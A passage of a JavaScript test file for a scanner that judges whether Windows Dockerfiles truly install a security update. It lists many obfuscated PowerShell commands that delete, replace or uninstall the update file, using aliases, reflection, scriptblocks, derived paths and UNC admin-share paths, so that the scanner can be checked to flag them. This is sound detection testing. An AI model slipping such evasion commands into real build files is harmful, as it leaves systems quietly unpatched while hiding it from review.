  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "IO File Delete": ps("[IO.File]::Delete('C:\\app\\update.msu')"),
    "IO File Copy": ps(
      "[IO.File]::Copy('C:\\evil.msu','C:\\app\\update.msu',$true)",
    ),
    "IO Directory Delete": ps("[IO.Directory]::Delete('C:\\app',$true)"),
    "Get-Item Delete": ps("(Get-Item 'C:\\app\\update.msu').Delete()"),
    "Set-Alias zap": ps("Set-Alias zap Remove-Item; zap C:\\app\\update.msu"),
    "sal alias of alias": ps(
      "sal zap ri; Set-Alias zap2 zap; zap2 C:\\app\\update.msu",
    ),
    "string Concat path": ps("ri ([string]::Concat('C:\\app\\upd','ate.msu'))"),
    "IO Path Combine": ps("ri ([IO.Path]::Combine('C:\\app','update.msu'))"),
    "scriptblock Create Invoke": ps(
      "[scriptblock]::Create('ri C:\\app\\update.msu').Invoke()",
    ),
    "UNC ipv6-literal admin share":
      "RUN ri \\\\::1.ipv6-literal.net\\C$\\app\\update.msu\n",
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "IO File Delete elsewhere": ps("[IO.File]::Delete('C:\\other\\x.msu')"),
    "IO File Exists": ps("[IO.File]::Exists('C:\\app\\update.msu')"),
    "defined alias elsewhere": ps(
      "Set-Alias zap Remove-Item; zap C:\\other\\x.msu",
    ),
    "defined alias unused": ps("Set-Alias zap Remove-Item"),
    "Concat elsewhere": ps("ri ([string]::Concat('C:\\other\\upd','ate.msu'))"),
    "scriptblock Create elsewhere": ps(
      "[scriptblock]::Create('ri C:\\other\\x.msu').Invoke()",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("exec-form, param, builder, junction, reflection traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const exec = (...argv) => "RUN " + JSON.stringify(argv) + "\n";
  const cases = {
    "exec-form Set-Alias": exec(
      "powershell",
      "-Command",
      "Set-Alias zap Remove-Item; zap C:\\app\\update.msu",
    ),
    "exec-form function": exec(
      "powershell",
      "-Command",
      "function zap { ri $args }; zap C:\\app\\update.msu",
    ),
    "exec-form scriptblock Create via call operator": exec(
      "powershell",
      "-Command",
      "& ([scriptblock]::Create('ri C:\\app\\update.msu'))",
    ),
    "exec-form scriptblock Create via Invoke-Command": exec(
      "powershell",
      "-Command",
      "Invoke-Command -ScriptBlock ([scriptblock]::Create('ri C:\\app\\update.msu'))",
    ),
    "function param": ps(
      "function zap { param($p) ri $p }; zap C:\\app\\update.msu",
    ),
    "ChangeExtension path": ps(
      "ri ([IO.Path]::ChangeExtension('C:\\app\\update.txt','msu'))",
    ),
    "GetEnvironmentVariable path": ps(
      "ri ([Environment]::GetEnvironmentVariable('SystemDrive') + '\\app\\update.msu')",
    ),
    "mklink junction":
      "RUN mklink /J C:\\link C:\\app && del C:\\link\\update.msu\n",
    "type variable delete": ps(
      "$t=[IO.File]; $t::Delete('C:\\app\\update.msu')",
    ),
    "reflection delete": ps(
      "[IO.File].GetMethod('Delete').Invoke($null,@('C:\\app\\update.msu'))",
    ),
    "UNC 127.1 admin share": "RUN ri \\\\127.1\\C$\\app\\update.msu\n",
    "UNC decimal-IP admin share":
      "RUN ri \\\\" + "2130706" + "433\\C$\\app\\update.msu\n",
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const fixedDir = tempTree({
    Dockerfile:
      fixed +
      exec(
        "powershell",
        "-Command",
        "Set-Alias zap wusa.exe; zap /uninstall /kb:5137284",
      ),
  });
  const fixedRun = run(["scan", fixedDir, "--json"]);
  assert.equal(fixedRun.code, 1, "exec-form fixed-tag alias uninstall");
  assert.equal(JSON.parse(fixedRun.stdout).overall, "AT-RISK");
  const controls = {
    "exec-form alias elsewhere": exec(
      "powershell",
      "-Command",
      "Set-Alias zap Remove-Item; zap C:\\other\\x.msu",
    ),
    "function param elsewhere": ps(
      "function zap { param($p) ri $p }; zap C:\\other\\x.msu",
    ),
    "ChangeExtension elsewhere": ps(
      "ri ([IO.Path]::ChangeExtension('C:\\other\\x.txt','msu'))",
    ),
    "GetEnvironmentVariable elsewhere": ps(
      "ri ([Environment]::GetEnvironmentVariable('SystemDrive') + '\\other\\x.msu')",
    ),
    "mklink junction elsewhere":
      "RUN mklink /J C:\\link C:\\other && del C:\\link\\x.msu\n",
    "reflection exists": ps(
      "[IO.File].GetMethod('Exists').Invoke($null,@('C:\\app\\update.msu'))",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("env concat and Environment builder traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "env SystemDrive concat": ps("ri ($env:SystemDrive + '\\app\\update.msu')"),
    "env windir concat": ps("ri ($env:windir + '\\..\\app\\update.msu')"),
    "env SystemRoot concat": ps(
      "ri ($env:SystemRoot + '\\..\\app\\update.msu')",
    ),
    "env ProgramFiles concat": ps(
      "ri ($env:ProgramFiles + '\\..\\app\\update.msu')",
    ),
    "env quoted": ps('ri \\"$env:SystemDrive\\app\\update.msu\\"'),
    "unknown env concat": ps("ri ($env:Whatever + '\\app\\update.msu')"),
    "GetFolderPath Windows": ps(
      "ri ([Environment]::GetFolderPath('Windows') + '\\..\\app\\update.msu')",
    ),
    "GetFolderPath enum": ps(
      "ri ([Environment]::GetFolderPath([Environment+SpecialFolder]::Windows) + '\\..\\app\\update.msu')",
    ),
    "GetFolderPath System": ps(
      "ri ([Environment]::GetFolderPath('System') + '\\..\\..\\app\\update.msu')",
    ),
    SystemDirectory: ps(
      "ri ([Environment]::SystemDirectory + '\\..\\..\\app\\update.msu')",
    ),
    GetTempPath: ps(
      "ri ([IO.Path]::GetTempPath() + '\\..\\..\\app\\update.msu')",
    ),
    GetCurrentDirectory: ps(
      "ri ([IO.Directory]::GetCurrentDirectory() + '\\update.msu')",
    ),
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "env concat elsewhere": ps("ri ($env:SystemDrive + '\\other\\x.msu')"),
    "GetFolderPath elsewhere": ps(
      "ri ([Environment]::GetFolderPath('Windows') + '\\other\\x.msu')",
    ),
    "SystemDirectory elsewhere": ps(
      "ri ([Environment]::SystemDirectory + '\\other\\x.msu')",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("prefix variable and builder return traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "prefix env SystemDrive": ps(
      "$a=$env:SystemDrive; ri ($a + '\\app\\update.msu')",
    ),
    "prefix env windir": ps(
      "$a=$env:windir; ri ($a + '\\..\\app\\update.msu')",
    ),
    "prefix two hop": ps(
      "$a=$env:SystemDrive; $b=$a; ri ($b + '\\app\\update.msu')",
    ),
    "prefix literal": ps("$a='C:'; ri ($a + '\\app\\update.msu')"),
    "prefix GetFolderPath": ps(
      "$a=[Environment]::GetFolderPath('Windows'); ri ($a + '\\..\\app\\update.msu')",
    ),
    "prefix SystemDirectory": ps(
      "$a=[Environment]::SystemDirectory; ri ($a + '\\..\\..\\app\\update.msu')",
    ),
    "function return": ps("function p { 'C:\\app\\update.msu' }; ri (p)"),
    "function return env": ps(
      "function p { $env:SystemDrive + '\\app\\update.msu' }; ri (p)",
    ),
    "Resolve-Path": ps("ri (Resolve-Path 'C:\\app\\update.msu')"),
    "Resolve-Path env concat": ps(
      "ri (Resolve-Path ($env:SystemDrive + '\\app\\update.msu'))",
    ),
    "Get-Item env value": ps(
      "ri ((Get-Item env:SystemDrive).Value + '\\app\\update.msu')",
    ),
    "Get-ChildItem env value": ps(
      "ri ((Get-ChildItem env:SystemDrive).Value + '\\app\\update.msu')",
    ),
    "Get-Location path": ps("ri ((Get-Location).Path + '\\update.msu')"),
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "prefix elsewhere": ps("$a='C:'; ri ($a + '\\other\\x.msu')"),
    "function return elsewhere": ps(
      "function p { 'C:\\other\\x.msu' }; ri (p)",
    ),
    "Resolve-Path elsewhere": ps("ri (Resolve-Path 'C:\\other\\x.msu')"),
    "Get-Item env elsewhere": ps(
      "ri ((Get-Item env:SystemDrive).Value + '\\other\\x.msu')",
    ),
    "read-only Exists underivable": ps(
      "[IO.File]::Exists($env:Whatever + '\\app\\update.msu')",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("args index, interpolation and builder alias traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "args index": ps("function zap { ri $args[0] }; zap C:\\app\\update.msu"),
    "interpolation shell": ps(
      '$a=$env:SystemDrive; ri \\"$a\\app\\update.msu\\"',
    ),
    "interpolation single outer":
      "RUN powershell -Command '$a=$env:SystemDrive; ri \"$a\\app\\update.msu\"'\n",
    "interpolation exec form":
      'RUN ["powershell","-Command","$a=$env:SystemDrive; ri \\"$a\\\\app\\\\update.msu\\""]\n',
    "gl alias": ps("ri ((gl).Path + '\\update.msu')"),
    "pwd alias WORKDIR":
      "WORKDIR C:\\app\n" + ps("ri ((pwd).Path + '\\update.msu')"),
    "Set-Variable positional": ps(
      "Set-Variable a $env:SystemDrive; ri ((Get-Variable a).Value + '\\app\\update.msu')",
    ),
    "sv gv alias": ps(
      "sv a $env:SystemDrive; ri ((gv a).Value + '\\app\\update.msu')",
    ),
    "Get-Variable after assign": ps(
      "$a=$env:SystemDrive; ri ((Get-Variable a).Value + '\\app\\update.msu')",
    ),
    "Get-Content env": ps(
      "ri ((Get-Content env:SystemDrive) + '\\app\\update.msu')",
    ),
    "gc env": ps("ri ((gc env:SystemDrive) + '\\app\\update.msu')"),
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "args index elsewhere": ps(
      "function zap { ri $args[0] }; zap C:\\other\\x.msu",
    ),
    "interpolation elsewhere": ps(
      '$a=$env:SystemDrive; ri \\"$a\\other\\x.msu\\"',
    ),
    "gl WORKDIR other":
      "WORKDIR C:\\other\n" + ps("ri ((gl).Path + '\\x.msu')"),
    "Set-Variable elsewhere": ps(
      "Set-Variable a $env:SystemDrive; ri ((Get-Variable a).Value + '\\other\\x.msu')",
    ),
    "Get-Content elsewhere": ps(
      "ri ((Get-Content env:SystemDrive) + '\\other\\x.msu')",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("subexpression, cast/ToString and relative cd traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "subexpression args": ps(
      'function zap { ri \\"$($args[0])\\" }; zap C:\\app\\update.msu',
    ),
    "subexpression Get-Content env": ps(
      'ri \\"$((Get-Content env:SystemDrive))\\app\\update.msu\\"',
    ),
    "subexpression Get-Variable": ps(
      '$a=$env:SystemDrive; ri \\"$((Get-Variable a).Value)\\app\\update.msu\\"',
    ),
    "subexpression gl WORKDIR":
      "WORKDIR C:\\app\n" + ps('ri \\"$((gl).Path)\\update.msu\\"'),
    "ToString args": ps(
      "function zap { ri $args[0].ToString() }; zap C:\\app\\update.msu",
    ),
    "ToString Get-Variable value": ps(
      "$a='C:'; ri ((Get-Variable a).Value.ToString() + '\\app\\update.msu')",
    ),
    "cast gc env": ps(
      "ri ([string](gc env:SystemDrive) + '\\app\\update.msu')",
    ),
    "cast prefix": ps("$a='C:'; ri ([string]$a + '\\app\\update.msu')"),
    "cd relative gl":
      "WORKDIR C:\\\n" + ps("cd app; ri ((gl).Path + '\\update.msu')"),
    "cd relative plain": "WORKDIR C:\\\n" + ps("cd app; ri update.msu"),
    "Set-Location relative":
      "WORKDIR C:\\\n" +
      ps("Set-Location app; ri ((Get-Location).Path + '\\update.msu')"),
    "cd dot relative":
      "WORKDIR C:\\\n" + ps("cd .\\app; ri ((gl).Path + '\\update.msu')"),
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "subexpression args elsewhere": ps(
      'function zap { ri \\"$($args[0])\\" }; zap C:\\other\\x.msu',
    ),
    "subexpression Get-Content elsewhere": ps(
      'ri \\"$((Get-Content env:SystemDrive))\\other\\x.msu\\"',
    ),
    "ToString args elsewhere": ps(
      "function zap { ri $args[0].ToString() }; zap C:\\other\\x.msu",
    ),
    "cast prefix elsewhere": ps("$a='C:'; ri ([string]$a + '\\other\\x.msu')"),
    "cd relative elsewhere":
      "WORKDIR C:\\\n" + ps("cd other; ri ((gl).Path + '\\x.msu')"),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("operator-built strings and pipeline strings derive or block safe", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const ps = (inner) => `RUN powershell -Command "${inner}"\n`;
  const cases = {
    "replace suffix subexpression": ps(
      "ri \\\"C:\\app\\$('update.txt' -replace 'txt','msu')\\\"",
    ),
    "replace whole subexpression": ps(
      "ri \\\"$('C:\\app\\update.txt' -replace 'txt','msu')\\\"",
    ),
    "creplace suffix subexpression": ps(
      "ri \\\"C:\\app\\$('update.txt' -creplace 'txt','msu')\\\"",
    ),
    "replace assignment subexpression": ps(
      "$b=\\\"C:\\app\\$('update.txt' -replace 'txt','msu')\\\"; ri $b",
    ),
    "replace exec-form suffix":
      'RUN ["powershell","-Command","ri \\"C:\\\\app\\\\$(\'update.txt\' -replace \'txt\',\'msu\')\\""]\n',
    "replace concat paren": ps(
      "ri ('C:\\app\\update.txt' -replace 'txt','msu')",
    ),
    "replace cd subexpression":
      "WORKDIR C:\\\n" +
      ps("cd \\\"$('axp' -replace 'x','p')\\\"; ri update.msu"),
    "format direct subexpression": ps(
      "ri \\\"C:\\app\\$('{0}' -f 'update.msu')\\\"",
    ),
    "format cd subexpression":
      "WORKDIR C:\\\n" + ps("cd \\\"$('{0}' -f 'app')\\\"; ri update.msu"),
    "format cd paren":
      "WORKDIR C:\\\n" + ps("cd ('{0}' -f 'app'); ri update.msu"),
    "format cd dollar-paren":
      "WORKDIR C:\\\n" + ps("cd $('{0}' -f 'app'); ri update.msu"),
    "format Set-Location subexpression":
      "WORKDIR C:\\\n" +
      ps("Set-Location \\\"$('{0}' -f 'app')\\\"; ri update.msu"),
    "format cd assignment":
      "WORKDIR C:\\\n" +
      ps("$d=\\\"$('{0}' -f 'app')\\\"; cd $d; ri update.msu"),
    "format assignment suffix": ps(
      "$b=\\\"C:\\app\\$('{0}' -f 'update.msu')\\\"; ri $b",
    ),
    "format concat double paren": ps("ri (('C:\\app\\{0}' -f 'update.msu'))"),
    "format assignment direct": ps(
      "$b=('C:\\app\\{0}' -f 'update.msu'); ri $b",
    ),
    "replace assignment direct": ps(
      "$b=('C:\\app\\update.txt' -replace 'txt','msu'); ri $b",
    ),
    "join assignment": ps("$b=@('C:\\app\\','update.msu') -join ''; ri $b"),
    "dotnet Delete replace paren": ps(
      "[IO.File]::Delete(('C:\\app\\update.txt' -replace 'txt','msu'))",
    ),
    "pipeline string subexpression suffix": ps(
      "\\\"C:\\app\\$('update.msu')\\\" | ri",
    ),
    "pipeline string subexpression whole": ps(
      "\\\"$('C:\\app\\update.msu')\\\" | ri",
    ),
    "pipeline replace subexpression": ps(
      "\\\"C:\\app\\$('update.txt' -replace 'txt','msu')\\\" | ri",
    ),
    "pipeline format paren": ps("('C:\\app\\{0}' -f 'update.msu') | ri"),
    "pipeline replace bare": ps(
      "'C:\\app\\update.txt' -replace 'txt','msu' | ri",
    ),
    "replace unknown suffix blocks": ps(
      "ri \\\"C:\\app\\$($env:Whatever -replace 'txt','msu')\\\"",
    ),
    "format unknown cd blocks":
      "WORKDIR C:\\\n" +
      ps("cd \\\"$('{0}' -f $env:Whatever)\\\"; ri update.msu"),
    "pipeline unknown subexpression blocks": ps(
      '\\"C:\\app\\$($env:Whatever)\\" | ri',
    ),
  };
  for (const [name, line] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "replace elsewhere": ps(
      "ri \\\"C:\\other\\$('x.txt' -replace 'txt','msu')\\\"",
    ),
    "format cd elsewhere":
      "WORKDIR C:\\\n" + ps("cd \\\"$('{0}' -f 'other')\\\"; ri x.msu"),
    "format double paren elsewhere": ps("ri (('C:\\other\\{0}' -f 'x.msu'))"),
    "replace assignment elsewhere": ps(
      "$b=\\\"C:\\other\\$('x.txt' -replace 'txt','msu')\\\"; ri $b",
    ),
    "pipeline string elsewhere": ps("\\\"C:\\other\\$('x.msu')\\\" | ri"),
    "pipeline format elsewhere": ps("('C:\\other\\{0}' -f 'x.msu') | ri"),
    "dotnet Delete replace elsewhere": ps(
      "[IO.File]::Delete(('C:\\other\\x.txt' -replace 'txt','msu'))",
    ),
    "read-only replace": ps(
      "[IO.File]::Exists(\\\"C:\\app\\$('update.txt' -replace 'txt','msu')\\\")",
    ),
  };
  for (const [name, line] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: sc + bound + line + install });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});
